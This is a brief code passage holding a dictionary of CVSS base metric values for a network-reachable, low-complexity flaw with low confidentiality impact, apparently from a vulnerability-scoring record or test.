                "attack_vector": "N",
                "attack_complexity": "L",
                "privileges_required": "N",
                "user_interaction": "N",
                "scope": "U",
                "confidentiality": "L",
                "integrity": "N",
                "availability": "N",
            }
        )
